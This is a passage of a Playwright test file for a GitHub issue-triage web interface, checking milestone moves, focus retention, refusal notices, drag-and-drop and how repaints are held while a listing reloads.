  assert.equal(moves.length, 3);
  // A listed row has a grip to drag it by.
  assert.equal(await fresh.locator('[data-group="m:3"] .item[data-issue="58"] .grip').getAttribute('draggable'), 'true');
  // A refusal is a notice, the select goes back to where the issue still is, and
  // the listing is read again, in case that is what the server and page differ on.
  await fresh.route('**/api/issue/milestone', (r) => r.fulfill({ status: 500, json: { error: '"x" is not an open milestone the Issues tab listed' } }));
  await fresh.locator('[data-group="m:3"] summary .count').click();
  await opened('m:3').selectOption('Needed soon');
  const again = fresh.waitForResponse('**/api/issues');
  await moveBtn('m:3').click();
  await fresh.waitForFunction(() => document.querySelector('#notices > li.bad .text')?.textContent.startsWith('#58 not moved: "x" is not an open milestone'));
  await again;
  await fresh.waitForFunction(() => document.querySelector('[data-group="m:3"] select.milestone[data-move="58"]')?.value === 'Not urgent');
  assert.equal(await opened('m:3').isDisabled(), false);
  await fresh.close();
});

/**
 * `path` answered by hand: each request waits in `held` until a test answers
 * it, so a read can be left out, or landed after a write it was sent before.
 */
async function holdRoute(p, path) {
  const held = [];
  await p.route(path, (r) => new Promise((done) => {
    held.push(async (json, status = 200) => { await r.fulfill({ status, json }); done(); });
  }));
  return held;
}
const until = async (what, ok) => {
  for (let n = 0; n < 100; n++) {
    if (await ok()) return;
    await new Promise((r) => setTimeout(r, 50));
  }
  assert.fail(`timed out waiting for ${what}`);
};
const toastText = (p) => p.locator('#toast').textContent();
/** `ISSUES` with #`number` on `milestone`, as GitHub lists it after a move. */
const issuesWith = (number, milestone) => ({ ...ISSUES, issues: ISSUES.issues.map((i) => (i.number === number ? { ...i, milestone } : i)) });
/** #58's opened row, in v1.0's group, and its Move pressed for `to`. */
async function moveOpened(p, number, to) {
  const row = p.locator(`.item[data-issue="${number}"]`);
  if (await row.locator('.disclose').getAttribute('aria-expanded') !== 'true') await row.locator('.disclose').click();
  await p.locator(`select.milestone[data-move="${number}"]`).selectOption(to);
  await p.locator(`.move-to:has(select[data-move="${number}"]) button`).click();
}

// The listing after a move takes seconds on a large repository, and triage is
// one move after another: the row goes on GitHub's answer to the write.
test('an issue moves group once GitHub has the move, without waiting for the listing to be read again', { skip }, async () => {
  const { fresh } = await issuesPage();
  const writes = await holdRoute(fresh, '**/api/issue/milestone');
  const reads = await holdRoute(fresh, '**/api/issues');
  await fresh.locator('[data-group="m:1"] summary .count').click();
  await moveOpened(fresh, 58, 'Needed soon');
  // While the write is out the row is where it was, and says it is moving.
  const go = fresh.locator('[data-group="m:1"] .move-to button');
  await until('Moving…', async () => await go.textContent() === 'Moving…');
  assert.equal(await go.isDisabled(), true);
  assert.equal(await fresh.locator('[data-group="m:1"] select.milestone').isDisabled(), true);
  assert.equal(await fresh.locator('[data-group="m:1"] select.milestone').inputValue(), 'Needed soon');
  await until('the write', () => writes.length === 1);
  await writes[0]({ ok: true });
  await fresh.waitForSelector('[data-group="m:4"] .item[data-issue="58"]', { state: 'attached', timeout: 5000 });
  assert.equal(await toastText(fresh), '#58 moved to Needed soon');
  assert.equal(await fresh.locator('[data-group="m:1"] .item').count(), 0);
  await until('the listing to be asked for', () => reads.length === 1);
  await fresh.close();
});

// Three issues to triage, so one has a row below it, one a row above, and the
// last of them only the group's line.
const TRIAGE = { ...ISSUES, issues: [...ISSUES.issues,
  ...[150, 151].map((number) => ({ number, title: `Untriaged ${number}`, url: `${REPO}/issues/${number}`, updatedAt: `2026-10-0${number - 145}T00:00:00Z`, body: '', milestone: null, labels: [] }))] };
const focusOn = (p, sel) => p.waitForFunction((s) => document.activeElement?.matches?.(s), sel, { timeout: 5000 });

test('moving issue after issue stays in the group they are moved from, with the focus on the next', { skip }, async () => {
  const { fresh } = await issuesPage(TRIAGE);
  const writes = await holdRoute(fresh, '**/api/issue/milestone');
  const reads = await holdRoute(fresh, '**/api/issues');
  await noToast(fresh);
  const row = (n) => `[data-group="m:none"] .item[data-issue="${n}"]`;
  const order = await fresh.$$eval('[data-group="m:none"] .item', (els) => els.map((e) => Number(e.dataset.issue)));
  const [first, second, third] = order;
  assert.equal(order.length, 3);
  await moveOpened(fresh, second, 'Needed soon');
  // At once, with the write still out, so the next can be opened meanwhile.
  await focusOn(fresh, `${row(third)} .disclose`);
  // The second move is made before the first has landed. Nothing is below the
  // last row, and the one above it is on its way out, so the focus goes past it.
  await moveOpened(fresh, third, 'Not urgent');
  await focusOn(fresh, `${row(first)} .disclose`);
  await until('the first write', () => writes.length >= 1);
  await writes[0]({ ok: true });
  await fresh.waitForSelector(`[data-group="m:4"]:not([open]) .item[data-issue="${second}"]`, { state: 'attached' });
  await until('the second write', () => writes.length >= 2);
  await writes[1]({ ok: true });
  await fresh.waitForSelector(`[data-group="m:3"]:not([open]) .item[data-issue="${third}"]`, { state: 'attached' });
  await focusOn(fresh, `${row(first)} .disclose`);
  // The listing landing behind them leaves the focus where it is.
  await until('the listing to be asked for', () => reads.length === 1);
  await reads[0](TRIAGE);
  await until('the read after the second move', () => reads.length === 2);
  await reads[1]({ ...TRIAGE, issues: TRIAGE.issues.map((i) => ({ ...i, title: `${i.title}!`, milestone: { [second]: 4, [third]: 3 }[i.number] ?? i.milestone })) });
  await fresh.waitForFunction((s) => document.querySelector(s)?.textContent.endsWith('!'), `${row(first)} .text`);
  await focusOn(fresh, `${row(first)} .disclose`);
  await fresh.close();
});

// Move is under the body, so pressing it has scrolled past the body, and when
// that goes with its row the next one is a body's height further up.
test('the next issue is still in view when a moved one with a long body leaves the list', { skip }, async () => {
  const many = Array.from({ length: 60 }, (_, n) => ({ number: 200 + n, title: `Untriaged ${200 + n}`, url: `${REPO}/issues/${200 + n}`,
    updatedAt: '2026-10-01T00:00:00Z', body: n === 30 ? 'A paragraph of it.\n\n'.repeat(80) : '', milestone: null, labels: [] }));
  const { fresh } = await issuesPage({ ...ISSUES, issues: many, total: 60, listed: 60 });
  const writes = await holdRoute(fresh, '**/api/issue/milestone');
  await holdRoute(fresh, '**/api/issues');
  await noToast(fresh);
  await moveOpened(fresh, 230, 'Needed soon');
  const next = await fresh.evaluate(() => document.querySelector('.item[data-issue="230"]').nextElementSibling.nextElementSibling.dataset.issue);
  const control = `[data-group="m:none"] .item[data-issue="${next}"] .disclose`;
  await focusOn(fresh, control);
  // How far down the list's own box it is.
  const down = () => fresh.evaluate((sel) => document.querySelector(sel).getBoundingClientRect().top - document.getElementById('queue-list').getBoundingClientRect().top, control);
  const was = await down();
  await until('the write', () => writes.length === 1);
  await writes[0]({ ok: true });
  await fresh.waitForSelector('[data-group="m:4"] .item[data-issue="230"]', { state: 'attached' });
  await focusOn(fresh, control);
  assert.ok(Math.abs(await down() - was) < 2, `${was}px down the list, then ${await down()}px`);
  // Nor does it end up behind the search, which stays at the top of the list: set
  // where the moved row and its short body, in leaving, would bring it there.
  await moveOpened(fresh, 240, 'Not urgent');
  await until('the short one\'s write', () => writes.length === 2);
  const under = await fresh.evaluate(() => {
    const row = document.querySelector('.item[data-issue="240"]');
    const after = row.nextElementSibling.nextElementSibling;
    const top = (el) => el.getBoundingClientRect().top;
    const list = document.getElementById('queue-list');
    list.scrollTop += top(after) - top(list) - (top(after) - top(row) + 8);
    return after.dataset.issue;
  });
  await focusOn(fresh, `.item[data-issue="${under}"] .disclose`);
  await writes[1]({ ok: true });
  await fresh.waitForSelector('[data-group="m:3"] .item[data-issue="240"]', { state: 'attached' });
  const gap = await fresh.evaluate((n) => document.querySelector(`.item[data-issue="${n}"] .disclose`).getBoundingClientRect().top
    - document.querySelector('#queue-body .pull-controls').getBoundingClientRect().bottom, under);
  assert.ok(gap >= -1, `${gap}px under the search`);
  // Scrolled away from, it is not scrolled back to.
  await moveOpened(fresh, Number(next), 'Not urgent');
  await until('the third write', () => writes.length === 3);
  await fresh.evaluate(() => { document.getElementById('queue-list').scrollTop = 0; });
  await writes[2]({ ok: true });
  await fresh.waitForSelector(`[data-group="m:3"] .item[data-issue="${next}"]`, { state: 'attached' });
  assert.equal(await fresh.evaluate(() => document.getElementById('queue-list').scrollTop), 0);
  await fresh.close();
});

test('every control on an issue\'s row keeps the focus when a listing lands', { skip }, async () => {
  const { fresh } = await issuesPage();
  const row = '.item[data-issue="149"]';
  let n = 0;
  await fresh.route('**/api/issues', (r) => { n += 1; return r.fulfill({ json: { ...ISSUES, issues: ISSUES.issues.map((i) => ({ ...i, title: `${i.title} ${n}` })) } }); });
  for (const control of ['.disclose', '.tag.issue', '.actions button:nth-child(1)', '.actions button:nth-child(2)']) {
    const before = n;
    await fresh.evaluate(([s]) => { document.querySelector('#queue-body .issue-reload').click(); document.querySelector(s).focus(); }, [`${row} ${control}`]);
    await fresh.waitForFunction(([s, t]) => document.querySelector(s).textContent.endsWith(` ${t}`), [`${row} .text`, before + 1]);
    assert.equal(await fresh.evaluate((s) => document.activeElement === document.querySelector(s), `${row} ${control}`), true, control);
  }
  await fresh.close();
});

// The next move is made while the last is out, so its toast would replace a
// refusal shown as one before it was read.
test('a refused move stays said until it is dismissed or made again, whatever the moves after it do', { skip }, async () => {
  const { fresh } = await issuesPage(TRIAGE);
  const writes = await holdRoute(fresh, '**/api/issue/milestone');
  await holdRoute(fresh, '**/api/issues');
  await noToast(fresh);
  const said = () => fresh.locator('#notices > li.bad .text').allTextContents();
  for (const n of [149, 150, 151]) await moveOpened(fresh, n, 'Needed soon');
  await until('the writes', () => writes.length === 3);
  await writes[0]({ error: 'no push access' }, 500);
  await writes[1]({ error: 'no answer' }, 500);
  await writes[2]({ ok: true });
  await until('the toast', async () => await toastText(fresh) === '#151 moved to Needed soon');
  assert.deepEqual((await said()).sort(), ['#149 not moved: no push access', '#150 not moved: no answer']);
  // Refused again, it is said once; moved, it is no longer true.
  await noToast(fresh);
  await moveOpened(fresh, 149, 'Not urgent');
  await until('the fourth write', () => writes.length === 4);
  await writes[3]({ error: 'still none' }, 500);
  await until('the second refusal', async () => (await said()).includes('#149 not moved: still none'));
  assert.equal((await said()).length, 2);
  await moveOpened(fresh, 149, 'Not urgent');
  await until('the fifth write', () => writes.length === 5);
  await writes[4]({ ok: true });
  await until('its notice to go', async () => (await said()).length === 1);
  assert.deepEqual(await said(), ['#150 not moved: no answer']);
  await fresh.close();
});

test('focus put elsewhere while an issue\'s move is out is left there', { skip }, async () => {
  const { fresh } = await issuesPage(TRIAGE);
  const writes = await holdRoute(fresh, '**/api/issue/milestone');
  await holdRoute(fresh, '**/api/issues');   // the fixture's listing has no moves in it
  await noToast(fresh);
  await moveOpened(fresh, 150, 'Needed soon');
  await until('the write', () => writes.length === 1);
  await fresh.locator('#queue-search').focus();
  await writes[0]({ ok: true });
  await fresh.waitForSelector('[data-group="m:4"] .item[data-issue="150"]', { state: 'attached' });
  await focusOn(fresh, '#queue-search');
  await fresh.close();
});

test('a listing of the issues asked for before a move does not put the row back when it lands after', { skip }, async () => {
  const { fresh } = await issuesPage();
  await fresh.route('**/api/issue/milestone', (r) => r.fulfill({ json: { ok: true } }));
  const reads = await holdRoute(fresh, '**/api/issues');
  await fresh.locator('#queue-body .issue-reload').click();
  await until('the first read', () => reads.length === 1);
  assert.equal(await dropRow(fresh, '[data-group="m:4"] summary', ISSUE_DRAG, 58), true);
  await fresh.waitForSelector('[data-group="m:4"] .item[data-issue="58"]', { state: 'attached', timeout: 5000 });
  await reads[0](ISSUES);
  await until('the read asked for after the move', () => reads.length === 2);
  assert.equal(await fresh.locator('[data-group="m:4"] .item[data-issue="58"]').count(), 1, 'the older read has it on v1.0');
  // The read asked for after the move is GitHub's word, whatever it says.
  await reads[1](issuesWith(58, 3));
  await fresh.waitForSelector('[data-group="m:3"] .item[data-issue="58"]', { state: 'attached', timeout: 5000 });
  await fresh.close();
});

// A toast sits over the pane's foot, and takes a mouse aimed at a row under it.
const noToast = (p) => p.evaluate(() => { document.getElementById('toast').hidden = true; });

// The repaint a focused select holds back is paid as the focus leaves it, which
// a press elsewhere is what does: paid there and then, it replaced the button
// under the pointer before the release, and the click never came.
test('a click that ends the hold on a repaint of the issues is not lost to it', { skip }, async () => {
  const { fresh } = await issuesPage();
  await noToast(fresh);
  await fresh.locator('[data-group="m:none"] .item .disclose').click();
  let answer;
  const answered = new Promise((r) => { answer = r; });
  await fresh.route('**/api/issues', async (r) => {
    await answered;
    return r.fulfill({ json: { ...ISSUES, issues: ISSUES.issues.map((i) => (i.number === 149 ? { ...i, title: 'Renamed' } : i)) } });
  });
  const read = fresh.waitForResponse('**/api/issues');
  await fresh.locator('#queue-body .issue-reload').click();
  await fresh.locator('select.milestone[data-move="149"]').focus();
  answer();
  await read;
  const title = fresh.locator('[data-group="m:none"] .item .text');
  await fresh.waitForTimeout(100);
  assert.equal(await title.textContent(), 'Add a PRs pane', 'held while the select has the focus');
  const box = await fresh.locator('[data-group="m:none"] .item .disclose').boundingBox();
  await fresh.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await fresh.mouse.down();
  await fresh.waitForTimeout(100);   // as long as a hand takes
  await fresh.mouse.up();
  await fresh.waitForFunction(() => document.querySelector('[data-group="m:none"] .item .text').textContent === 'Renamed', null, { timeout: 5000 });
  assert.equal(await fresh.locator('[data-group="m:none"] .item .disclose').getAttribute('aria-expanded'), 'false', 'the click shut the row');
  await fresh.close();
});

// A fold is recorded by its toggle event, which comes after the click and, mostly,
// after the redraw the release lets through. Once for each folded group, since
// which comes first is the browser's to choose.
test('a click on a group\'s line that ends the hold on a repaint opens the group', { skip }, async () => {
  const { fresh } = await issuesPage();
  await noToast(fresh);
  await fresh.locator('[data-group="m:none"] .item .disclose').click();
  const reads = await holdRoute(fresh, '**/api/issues');
  for (const [n, group] of ['m:2', 'm:1', 'm:4', 'm:3'].entries()) {
    await fresh.locator('#queue-body .issue-reload').click();
    await until('the read', () => reads.length === n + 1);
    await fresh.locator('select.milestone[data-move="149"]').focus();
    const landed = fresh.waitForResponse('**/api/issues');
    await reads[n]({ ...ISSUES, issues: ISSUES.issues.map((i) => ({ ...i, title: `${i.title} ${n}` })) });
    await landed;
    await fresh.waitForTimeout(100);
    const line = fresh.locator(`[data-group="${group}"] summary .count`).first();
    await line.scrollIntoViewIfNeeded();   // or the press lands outside the window
    const box = await line.boundingBox();
    await fresh.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
    await fresh.mouse.down();
    await fresh.waitForTimeout(50);
    await fresh.mouse.up();
    await fresh.waitForFunction((t) => document.querySelector('[data-group="m:none"] .item .text').textContent.endsWith(t), ` ${n}`, { timeout: 5000 });
    await fresh.waitForTimeout(50);   // for the new <details>' own toggle event
    assert.equal(await fresh.locator(`[data-group="${group}"]`).evaluate((d) => d.open), true, group);
  }
  await fresh.close();
});

// A native menu takes the release that closes it, so the page never hears the
// press end. Headless browsers draw no such menu: each press here is one whose
// release does not come, with what the page does hear of it.
test('a press whose release a menu takes does not hold the issues\' repaints', { skip }, async () => {
  const { fresh } = await issuesPage();
  await noToast(fresh);
  let n = 0;
  await fresh.route('**/api/issues', (r) => { n += 1; return r.fulfill({ json: { ...ISSUES, issues: ISSUES.issues.map((i) => ({ ...i, title: `${i.title} ${n}` })) } }); });
  const title = '[data-group="m:none"] .item .text';
  const hear = (type, init) => fresh.evaluate(([sel, type, init]) => {
    const E = type === 'contextmenu' ? MouseEvent : PointerEvent;
    document.querySelector(sel).dispatchEvent(new E(type, { bubbles: true, cancelable: true, ...init }));
  }, [title, type, init]);
  const presses = {
    'a right-click': ['right', () => {}],
    'a Ctrl+click on a Mac': ['left', () => hear('contextmenu', { button: 0, ctrlKey: true })],
    'a press the pointer is back from with nothing down': ['left', () => hear('pointermove', { buttons: 0 })],
  };
  for (const [what, [button, then]] of Object.entries(presses)) {
    const before = n;
    await fresh.hover(title);
    await fresh.mouse.down({ button });
    await then();
    await fresh.evaluate(() => document.querySelector('#queue-body .issue-reload').click());
    await until(`the listing to be drawn after ${what}`, async () => (await fresh.locator(title).textContent()).endsWith(` ${before + 1}`));
    await fresh.mouse.up({ button });
  }
  // The middle button does click: it opens a row's #N link in a new tab.
  await fresh.hover(title);
  await fresh.mouse.down({ button: 'middle' });
  const landed = fresh.waitForResponse('**/api/issues');
  await fresh.evaluate(() => document.querySelector('#queue-body .issue-reload').click());
  await landed;
  await fresh.waitForTimeout(100);
  assert.ok((await fresh.locator(title).textContent()).endsWith(` ${n - 1}`), 'held while the middle button is down');
  await fresh.mouse.up({ button: 'middle' });
  await until('the listing to be drawn', async () => (await fresh.locator(title).textContent()).endsWith(` ${n}`));
  await fresh.close();
});

// A press on the title selects it, which a draggable row would have made a drag.
test('an issue row\'s title can be selected with the mouse', { skip }, async () => {
  const { fresh } = await issuesPage();
  await noToast(fresh);
  const box = await fresh.locator('[data-group="m:none"] .item .text').boundingBox();
  await fresh.mouse.move(box.x + 2, box.y + box.height / 2);
  await fresh.mouse.down();
  await fresh.mouse.move(box.x + 60, box.y + box.height / 2, { steps: 5 });
  await fresh.mouse.up();
  assert.ok((await fresh.evaluate(() => getSelection().toString())).length > 3);
  await fresh.close();
});

/**
 * A queue pane tall enough for a drag's every target to be on screen before
 * the press (tools/CLAUDE.md: Chromium's emulated drag starts on whatever has
 * scrolled under the pointer). At the pane's default height the list under
 * the strip is 143px, and a listing's lower groups are below it.
 */
async function tallQueue(p) {
  await p.setViewportSize({ width: 1280, height: 1000 });
  await p.evaluate(() => document.querySelector('main').style.setProperty('--h-queue', '400px'));
}

// Chromium only: Firefox gets no HTML5 drag events from dragTo (tools/CLAUDE.md).
// Each target is a folded group's line, on screen before the press.
test('the grip\'s drag moves an issue, and a link\'s drag, its own group or a closed milestone does not', { skip: skip || (engineName === 'firefox' && 'dragTo sends Firefox no drag events') }, async () => {
  const { fresh } = await issuesPage({ ...ISSUES,
    milestones: [...ISSUES.milestones, { number: 7, title: 'v0.0', dueOn: null, description: '', closed: true }] });
  await noToast(fresh);
  await tallQueue(fresh);
  const moves = [];
  await fresh.route('**/api/issue/milestone', (r) => { moves.push(r.request().postDataJSON()); return r.fulfill({ json: { ok: true } }); });
  const row = fresh.locator('[data-group="m:none"] .item');
  await row.locator('.tag.issue').dragTo(fresh.locator('[data-group="m:4"] summary'));
  await row.locator('.grip').dragTo(fresh.locator('[data-group="m:7"] summary'));
  await row.locator('.grip').dragTo(fresh.locator('[data-group="m:none"] summary'));
  const again = fresh.waitForResponse('**/api/issues');
  await row.locator('.grip').dragTo(fresh.locator('[data-group="m:4"] summary'));
  await again;
  assert.deepEqual(moves, [{ number: 149, milestone: 'Needed soon' }]);
  await fresh.close();
});

// Each visit and each move reads a listing that takes seconds, so one lands in
// the middle of whatever is being done. It waits until that is over.
test('a listing landing during a drag or with a row\'s select in use waits for it to end', { skip }, async () => {
  const { fresh } = await issuesPage();
  const retitled = { ...ISSUES, issues: ISSUES.issues.map((i) => ({ ...i, title: `${i.title} (new)` })) };
  await fresh.locator('[data-group="m:none"] .item .disclose').click();
  const title = fresh.locator('[data-group="m:none"] .item .text');
  const was = await title.textContent();
  // A listing is out, and answers only when told to.
  const land = async () => {
    let answer;
    const asked = new Promise((res) => { answer = res; });
    await fresh.route('**/api/issues', async (r) => { await asked; await r.fulfill({ json: retitled }); });
    await fresh.locator('#queue-body .tab[data-tab="local"]').click();
    await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
    const landed = fresh.waitForResponse('**/api/issues');
    return async () => { answer(); await landed; await fresh.evaluate(() => new Promise((res) => setTimeout(res))); };
  };

  // The select, and what is left of the row after it: same element, old listing.
  let answer = await land();
  const pick = fresh.locator('[data-group="m:none"] .issue-body select.milestone');
  await pick.focus();
  await fresh.evaluate(() => { window.held = document.querySelector('[data-group="m:none"] .issue-body select.milestone'); });
  await answer();
  assert.equal(await fresh.evaluate(() => window.held.isConnected), true);
  assert.equal(await title.textContent(), was);
  await fresh.evaluate(() => document.activeElement.blur());
  await fresh.waitForFunction((t) => document.querySelector('[data-group="m:none"] .item .text').textContent !== t, was);
  assert.equal(await fresh.evaluate(() => window.held.isConnected), false);

  // A poll's repaint leaves it alone too. Clicked from the page: a real click
  // takes the focus away, which is the end of the hold.
  await pick.focus();
  await fresh.evaluate(() => { window.held = document.querySelector('[data-group="m:none"] .issue-body select.milestone'); });
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue: [{ text: 'new', done: false, deleted: false }] } }));
  const polled = fresh.waitForResponse('**/api/status');
  await fresh.evaluate(() => document.getElementById('pr-refresh').click());
  await polled;
  await fresh.evaluate(() => new Promise((res) => setTimeout(res)));
  assert.equal(await fresh.evaluate(() => window.held.isConnected), true);
  await fresh.evaluate(() => document.activeElement.blur());

  // The drag: the row stays until its dragend, whose event needs the row there.
  answer = await land();
  const before = await title.textContent();
  await fresh.evaluate(() => {
    window.held = document.querySelector('[data-group="m:none"] .item .grip');
    window.held.dispatchEvent(new DragEvent('dragstart', { bubbles: true, dataTransfer: new DataTransfer() }));
  });
  retitled.issues = retitled.issues.map((i) => ({ ...i, title: `${i.title} again` }));
  await answer();
  assert.equal(await fresh.evaluate(() => window.held.isConnected), true);
  assert.equal(await title.textContent(), before);
  await fresh.evaluate(() => window.held.dispatchEvent(new DragEvent('dragend', { bubbles: true })));
  assert.match(await title.textContent(), /again$/);
  await fresh.close();
});

// The PR #N tab's Mentions are drawn as the Issues tab draws a row, from the
// same listing, and one that is an open issue here is the listing's own row,
// body, labels and all -- with no grip to drag, since nothing on this tab is
// a drop target.
test('the PR #N tab\'s Mentions are the Issues tab\'s rows, and a mention that is listed opens like any row', { skip }, async () => {
  const { fresh } = await issuesPage({ ...ISSUES, mentions: [
    { number: 66, url: 'https://github.com/gaurav/prcoder/issues/66', title: 'Show whether each linked issue is still open', kind: 'issue', state: 'OPEN', updatedAt: '2026-10-09T00:00:00Z' },
    { number: 7, url: `${REPO}/issues/7`, title: 'Per-route locking', kind: 'pull', state: 'MERGED', updatedAt: '2026-09-01T00:00:00Z' },
    { number: 8, url: `${REPO}/pull/8`, title: 'Still in review', kind: 'pull', state: 'OPEN', updatedAt: '2026-08-01T00:00:00Z' }] },
  [{ number: 7, url: `${REPO}/issues/7`, closes: false, title: 'Per-route locking' },
    { number: 8, url: `${REPO}/pull/8`, closes: false, title: 'Still in review' },
    { number: 66, url: 'https://github.com/gaurav/prcoder/issues/66', closes: false, title: 'Show whether each linked issue is still open' }]);
  assert.equal(await fresh.locator('[data-group="mentioned"]').count(), 0, 'the Issues tab is the repository\'s issues alone');
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  assert.deepEqual((await groupsOf(fresh)).map((g) => g.split('|').slice(0, 2).join('|')), ['tasks|Checklist (2)', 'mentioned|Mentions (3)']);
  const rows = fresh.locator('[data-group="mentioned"] .item');
  // The tag says which is a pull request, so the text needs only its state --
  // and an open one, like an open issue, is not dimmed and needs none.
  assert.deepEqual(await rows.locator('.text').allTextContents(), ['Show whether each linked issue is still open', 'Per-route locking · merged', 'Still in review']);
  // #7 and #8 are the pull request's repository's, not the one prcoder is in.
  assert.deepEqual(await rows.locator('.tag:not(.label)').allTextContents(),
    ['#66', 'PR heal-data-stewards/heal-vlmd-AI-pipeline#7', 'PR heal-data-stewards/heal-vlmd-AI-pipeline#8']);
  assert.equal(await rows.locator('.tag.pull').count(), 2);
  assert.deepEqual(await rows.evaluateAll((ls) => ls.map((l) => l.classList.contains('closed'))), [false, true, false]);
  assert.equal(await rows.nth(0).locator('button.disclose').count(), 1);
  assert.equal(await rows.nth(1).locator('button.disclose').count(), 0, 'a mention with no body has nothing to open');
  assert.deepEqual(await rows.evaluateAll((ls) => ls.map((l) => l.querySelector('.grip')?.getAttribute('draggable') ?? null)), [null, null, null], 'nothing here drags');
  // The listed one opens to its body, with the move control the Issues tab's row has.
  await rows.nth(0).locator('button.disclose').click();
  assert.equal(await fresh.locator('[data-group="mentioned"] .issue-body select.milestone').count(), 1);
  await fresh.close();
});

// The mentions are looked up for the pull request that was on screen when
// the listing was asked for; a poll that brings a description mentioning
// something new, while the PR #N tab is up, asks again, and the new mention
// reads `…` until it lands, rather than not found.
test('a mention the description gains while the PR #N tab is open is looked up', { skip }, async () => {
  const seven = { number: 7, url: `${REPO}/issues/7`, title: 'Per-route locking', kind: 'issue', state: 'OPEN', updatedAt: '2026-09-01T00:00:00Z' };
  const { fresh } = await issuesPage({ ...ISSUES, mentions: [seven] });
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  await fresh.waitForSelector('[data-group="mentioned"] .item');
  let release;
  const held = new Promise((r) => { release = r; });
  await fresh.route('**/api/issues', async (r) => { await held; return r.fulfill({ json: { ...ISSUES, mentions: [seven,
    { number: 9, url: `${REPO}/issues/9`, title: 'Newly mentioned', kind: 'issue', state: 'OPEN', updatedAt: '2026-10-01T00:00:00Z' }] } }); });
  const asked = fresh.waitForRequest('**/api/issues');
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', pr: { ...pr, issues: [
    ...pr.issues, { number: 9, url: `${REPO}/issues/9`, closes: false, title: 'Newly mentioned' }] } } }));
  await fresh.click('#pr-refresh');
  await asked;
  const rows = fresh.locator('[data-group="mentioned"] .item');
  await fresh.waitForFunction(() => document.querySelectorAll('[data-group="mentioned"] .item').length === 2);
  assert.deepEqual(await rows.locator('.text').allTextContents(), ['Per-route locking', '…']);
  assert.equal(await rows.nth(1).evaluate((l) => l.classList.contains('closed')), false, 'not looked up is not dimmed');
  release();
  await fresh.waitForFunction(() => document.querySelector('[data-group="mentioned"] .item .text')?.textContent === 'Newly mentioned');
  await fresh.close();
});

// By number alone the two rows are one, and Enter on the wrong one's ▶ types the
// wrong issue into the coding agent.
test('a listing landing on the PR #N tab leaves the focus on its row when another repository\'s issue has the same number', { skip }, async () => {
  const { fresh } = await issuesPage(ISSUES, [
    { number: 3, url: `${REPO}/issues/3`, closes: false, title: 'Ours' },
    { number: 3, url: 'https://github.com/other/repo/issues/3', closes: true, title: 'Theirs' },
  ]);
  const reads = await holdRoute(fresh, '**/api/issues');
  await fresh.locator('#queue-body .issue-reload').click();
  await until('the read', () => reads.length === 1);
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  await fresh.locator('[data-group="closes"] .item .actions button').first().focus();
  await reads[0]({ ...ISSUES, mentions: [{ number: 3, title: 'Ours, as read', state: 'OPEN', kind: 'issue', url: `${REPO}/issues/3`, updatedAt: '2026-10-02T00:00:00Z' }] });
  await fresh.waitForFunction(() => document.querySelector('[data-group="mentioned"] .item .text')?.textContent === 'Ours, as read', null, { timeout: 5000 });
  assert.equal(await fresh.evaluate(() => document.activeElement.closest('[data-group]')?.dataset.group), 'closes');
  await fresh.close();
});

// A switch to another pull request reads the listing once, for the one
// switched to. Until 2026-11-17 the read was recorded as asked about the one
// just left, so the next poll read all five pages again.
test('a switch to another pull request reads the issues once, for the one switched to', { skip }, async () => {
  const { fresh } = await issuesPage();
  const asked = [];
  await fresh.route('**/api/issues', (r) => { asked.push(1); return r.fulfill({ json: ISSUES }); });
  const other = { ...pr, number: 13, url: `${REPO}/pull/13`, issues: [{ number: 9, url: `${REPO}/issues/9`, closes: false, title: 'Elsewhere' }] };
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', pr: other } }));
  const read = fresh.waitForResponse('**/api/issues');
  await fresh.click('#pr-refresh');
  await read;
  await fresh.waitForFunction(() => !document.querySelector('#queue-body .issue-groups .pull-note')?.textContent.includes('updating'));
  for (let n = 0; n < 2; n++) {
    const polled = fresh.waitForResponse('**/api/status');
    await fresh.click('#pr-refresh');
    await polled;
  }
  assert.deepEqual(asked, [1], 'one read for the switch, none for the polls after it');
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  await fresh.waitForSelector('[data-group="mentioned"] .item');
  assert.deepEqual(asked, [1], 'nor for a visit to PR #13');
  await fresh.close();
});

// A listed mention on the PR #N tab, for the tests of its Move: the listing's
// #66, which the description mentions without closing.
const SIXTY_SIX = { number: 66, url: 'https://github.com/gaurav/prcoder/issues/66', title: 'Show whether each linked issue is still open', kind: 'issue', state: 'OPEN', updatedAt: '2026-10-09T00:00:00Z' };
const MENTIONS_66 = [{ number: 66, url: SIXTY_SIX.url, closes: false, title: SIXTY_SIX.title }];
/** ISSUES with #66 on milestone `to`, and `mentions` looked up. */
const with66On = (to, mentions = [SIXTY_SIX]) => ({ ...ISSUES, mentions, issues: ISSUES.issues.map((i) => (i.number === 66 ? { ...i, milestone: to } : i)) });

// A Move asks for the listing again, and one already out was asked for
// before the write; the PR #N tab draws the listing too, so it gets the read
// after as the Issues tab does. Until 2026-11-17 only the Issues tab did, and
// the row kept its old milestone.
test('a Move on the PR #N tab while the issues are being read is read again after', { skip }, async () => {
  const { fresh } = await issuesPage({ ...ISSUES, mentions: [SIXTY_SIX] }, MENTIONS_66);
  await fresh.route('**/api/issue/milestone', (r) => r.fulfill({ json: { ok: true } }));
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  await fresh.locator('[data-group="mentioned"] .item[data-issue="66"] .disclose').click();
  // A read out, held: a poll whose description mentions something new asks.
  const nine = { number: 9, url: `${REPO}/issues/9`, closes: false, title: 'Newly mentioned' };
  let release;
  const held = new Promise((r) => { release = r; });
  let reads = 0;
  let second;
  const readAgain = new Promise((r) => { second = r; });
  await fresh.route('**/api/issues', async (r) => {
    const n = ++reads;
    if (n === 1) await held;
    if (n === 2) second();
    return r.fulfill({ json: n === 1 ? with66On(2, [SIXTY_SIX, { number: 9 }]) : with66On(4, [SIXTY_SIX, { number: 9 }]) });
  });
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', pr: { ...pr, issues: [...MENTIONS_66, nine] } } }));
  const asked = fresh.waitForRequest('**/api/issues');
